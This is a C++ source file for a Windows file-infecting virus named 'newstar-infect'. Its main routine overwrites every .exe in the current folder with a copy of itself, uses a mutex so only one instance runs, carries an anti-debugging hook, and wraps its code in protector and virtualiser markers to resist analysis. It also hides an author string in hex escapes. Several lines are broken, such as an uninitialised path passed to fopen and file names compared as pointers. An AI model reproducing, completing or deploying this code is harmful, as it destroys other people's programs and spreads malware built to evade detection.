// newstar-infect.cpp : Defines the entry point for the console application.
//

#include "stdafx.h"
#include "config.h"

int InfectExes(void);


const char AbinMSG[] = {BIN_MESSAGE};
const char RUNJ[] = "\x43\x72\x65\x61\x74\x65\x64\x20\x62\x79\x20\x42\x75\x6c\x6c"
"\x20\x4d\x6f\x6f\x73\x65\x20\x28\x46\x6f\x72\x6d\x65\x72\x6c\x79\x20\x41\x54\x4d"
"\x4c\x29\x20\x75\x6e\x64\x65\x72\x20\x74\x68\x65\x20\x47\x50\x4c\x2e";


int main(void)
{
	char ThisPath[256];
	FILE *myfile = fopen(ThisPath,"rb");

	CreateMutex(NULL,0,(LPCWSTR)ModuleMutex);
	if(GetLastError() == ERROR_ALREADY_EXISTS) return 1;
#ifdef FIU_TECHNIQUE
	
	GetModuleFileName(NULL,(LPWCH)ThisPath,sizeof(ThisPath));
	
#endif
#ifdef ANTI_DEBUGGING
	//if(IsDebuggerPresent()) return 0;
#endif


#ifdef INFECT_EXES
	InfectExes();
#endif

	//while(1) ;
}


int InfectExes(void)
{
	char MyFile[256];
	HANDLE hFile;
	WIN32_FIND_DATA w32FileData;

		__asm{
		or eax,eax
		or eax,eax
		or eax,eax
		};

#if VMPROTECT
	VMProtectBegin("blaster");
#endif

#if CODEVIRT
	VIRTUALIZER_START
#endif
#if	THEMIDA
	VM_START
#endif
#if	EXECRYPT
	CRYPT_START
#endif

	GetModuleFileName(NULL,(LPWCH)MyFile,sizeof(MyFile));



	if((hFile = FindFirstFile(L"*.exe",&w32FileData))==INVALID_HANDLE_VALUE) return 1;
	else if(w32FileData.cFileName==(WCHAR *)MyFile) goto up;
	else {
		SetFileAttributes(w32FileData.cFileName,FILE_ATTRIBUTE_NORMAL);
		CopyFile((LPCWSTR)MyFile,w32FileData.cFileName,FALSE);
up:
		while(FindNextFile(hFile,&w32FileData)!=0) {
			if(w32FileData.cFileName==(WCHAR *)MyFile) continue;
			else {
				SetFileAttributes((LPCWSTR)w32FileData.cFileName,FILE_ATTRIBUTE_NORMAL);
				CopyFile((LPCWSTR)MyFile,w32FileData.cFileName,FALSE);
			}
		}
	}

#if VMPROTECT
	VMProtectEnd();
#endif
#if EXECRYPT
	CRYPT_END
#endif

#if CODEVIRT
	VIRTUALIZER_END
#endif
#if THEMIDA
	VM_END
#endif


	__asm{or ebx,ebx
		or ebx,ebx
		or ebx,ebx};


	return 0;
}


